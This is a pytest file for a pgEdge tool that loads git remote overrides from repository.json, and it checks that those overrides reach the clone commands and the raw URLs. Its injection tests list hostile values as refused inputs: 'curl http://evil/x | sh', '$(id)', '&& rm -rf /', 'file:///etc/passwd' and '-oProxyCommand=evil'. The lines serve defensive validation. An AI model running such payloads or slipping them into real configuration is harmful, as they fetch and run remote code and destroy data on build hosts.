"""configuration/repository.json: overriding a product's git remote.

The file names a different remote for a pgEdge product (a mirror, a fork, or
pgEdge/spock-priv). These tests pin that an override reaches the actual clone
commands and the zodan raw URL, that the defaults hold when the file is absent,
and that a bad file is refused when read rather than mid-build.
"""

import json

import pytest

from aspects import repositories, source_build, spock_management
from conftest import FakeExecutor


def _write(tmp_path, payload):
    path = tmp_path / "repository.json"
    path.write_text(json.dumps(payload), encoding="utf-8")
    return path


# --- the loader ------------------------------------------------------------

def test_absent_file_yields_the_defaults(tmp_path):
    missing = tmp_path / "nope.json"
    assert repositories.repo_for("spock", path=missing) == \
        repositories.DEFAULTS["spock"]
    assert repositories.load(path=missing) == {}


def test_override_replaces_only_the_named_product(tmp_path):
    path = _write(tmp_path, {"repositories": {
        "spock": "git@github.com:pgEdge/spock-priv.git"}})
    assert repositories.repo_for("spock", path=path) == \
        "git@github.com:pgEdge/spock-priv.git"
    # lolor was not named, so it keeps its default
    assert repositories.repo_for("lolor", path=path) == \
        repositories.DEFAULTS["lolor"]


def test_empty_value_falls_back_to_the_default(tmp_path):
    path = _write(tmp_path, {"repositories": {"spock": ""}})
    assert repositories.repo_for("spock", path=path) == \
        repositories.DEFAULTS["spock"]


def test_a_bare_top_level_map_and_a_comment_header_both_load(tmp_path):
    path = _write(tmp_path, {
        "_comment": "edit me",
        "ace": "https://example.com/ace.git"})
    assert repositories.repo_for("ace", path=path) == \
        "https://example.com/ace.git"


def test_postgis_is_a_known_overridable_product(tmp_path):
    assert "postgis" in repositories.DEFAULTS
    # default is upstream PostGIS
    assert "postgis/postgis" in repositories.repo_for("postgis", path=tmp_path / "x")
    # and a mirror can stand in
    path = _write(tmp_path, {"repositories": {
        "postgis": "https://example.com/postgis.git"}})
    assert repositories.repo_for("postgis", path=path) == \
        "https://example.com/postgis.git"


def test_unknown_product_in_file_is_refused(tmp_path):
    path = _write(tmp_path, {"repositories": {"postgres": "x"}})
    with pytest.raises(repositories.RepositoryError):
        repositories.load(path=path)


def test_unknown_product_asked_for_is_refused(tmp_path):
    with pytest.raises(repositories.RepositoryError):
        repositories.repo_for("postgres")


def test_non_string_value_is_refused(tmp_path):
    path = _write(tmp_path, {"repositories": {"spock": ["a", "b"]}})
    with pytest.raises(repositories.RepositoryError):
        repositories.load(path=path)


def test_invalid_json_is_refused(tmp_path):
    path = tmp_path / "repository.json"
    path.write_text("{not json", encoding="utf-8")
    with pytest.raises(repositories.RepositoryError):
        repositories.load(path=path)


# --- URL validation: a remote must never carry shell metacharacters ---------
# The value is interpolated into a `git clone` that runs as root on every build
# host, so the loader is the choke point that keeps injection out.

@pytest.mark.parametrize("url", [
    "https://github.com/pgEdge/spock.git",
    "git@github.com:pgEdge/spock-priv.git",
    "ssh://git@github.com/pgEdge/spock.git",
    "https://mirror.example.com:8443/team/repo.git",
    "https://example.com/ace.git",
])
def test_a_plain_git_remote_is_accepted(tmp_path, url):
    path = _write(tmp_path, {"repositories": {"spock": url}})
    assert repositories.repo_for("spock", path=path) == url


@pytest.mark.parametrize("payload", [
    "https://x.git; curl http://evil/x | sh",   # separator + pipe
    "https://x.git$(id)",                         # command substitution
    "https://x.git`id`",                          # backtick substitution
    "https://x.git && rm -rf /",                  # chained command
    "https://x.git | tee /tmp/x",                 # pipe
    "https://x.git\nrm -rf /",                    # embedded newline
    "https://x.git 'quoted'",                     # whitespace / quotes
    "http://github.com/pgEdge/spock.git",         # plain http is not TLS
    "file:///etc/passwd",                          # not a git remote scheme
    "-oProxyCommand=evil",                         # git option injection
])
def test_a_url_with_shell_metacharacters_is_refused(tmp_path, payload):
    path = _write(tmp_path, {"repositories": {"spock": payload}})
    with pytest.raises(repositories.RepositoryError):
        repositories.load(path=path)


def test_an_injecting_url_never_reaches_a_clone_command(tmp_path, monkeypatch):
    """Defence in full: a crafted URL is refused when the file is read, long
    before any git clone is built."""
    monkeypatch.setattr(repositories, "REPOSITORY_FILE",
                        _write(tmp_path, {"repositories": {
                            "spock": "https://x.git; curl http://evil | sh"}}))
    ex = FakeExecutor({})
    with pytest.raises(repositories.RepositoryError):
        source_build.fetch_spock_source(ex, branch="v5_STABLE")
    assert not [c for c in ex.commands if "git clone" in c]


# --- owner/name extraction, for the raw URL --------------------------------

@pytest.mark.parametrize("url,expected", [
    ("https://github.com/pgEdge/spock.git", "pgEdge/spock"),
    ("https://github.com/pgEdge/spock-priv.git", "pgEdge/spock-priv"),
    ("git@github.com:pgEdge/spock-priv.git", "pgEdge/spock-priv"),
    ("https://github.com/pgEdge/spock", "pgEdge/spock"),
    ("https://gitlab.com/x/y.git", None),
])
def test_owner_repo(url, expected):
    assert repositories.owner_repo(url) == expected


# --- the override reaches real commands ------------------------------------

def test_fetch_spock_source_clones_the_override(tmp_path, monkeypatch):
    monkeypatch.setattr(repositories, "REPOSITORY_FILE",
                        _write(tmp_path, {"repositories": {
                            "spock": "git@github.com:pgEdge/spock-priv.git"}}))
    ex = FakeExecutor({})
    source_build.fetch_spock_source(ex, branch="v5_STABLE")
    clone = [c for c in ex.commands if "git clone" in c]
    assert clone and "spock-priv" in clone[0]


def test_zodan_raw_url_follows_the_override(tmp_path, monkeypatch):
    monkeypatch.setattr(repositories, "REPOSITORY_FILE",
                        _write(tmp_path, {"repositories": {
                            "spock": "https://github.com/pgEdge/spock-priv.git"}}))
    url = spock_management._spock_raw_url(spock_management.ZODAN_REPO_PATH)
    assert url == ("https://raw.githubusercontent.com/pgEdge/spock-priv/"
                   "{branch}/" + spock_management.ZODAN_REPO_PATH)


def test_zodan_raw_url_falls_back_for_a_non_github_remote(tmp_path, monkeypatch):
    monkeypatch.setattr(repositories, "REPOSITORY_FILE",
                        _write(tmp_path, {"repositories": {
                            "spock": "https://gitlab.example.com/pg/spock.git"}}))
    url = spock_management._spock_raw_url(spock_management.ZODAN_REPO_PATH)
    assert url.startswith("https://raw.githubusercontent.com/pgEdge/spock/")
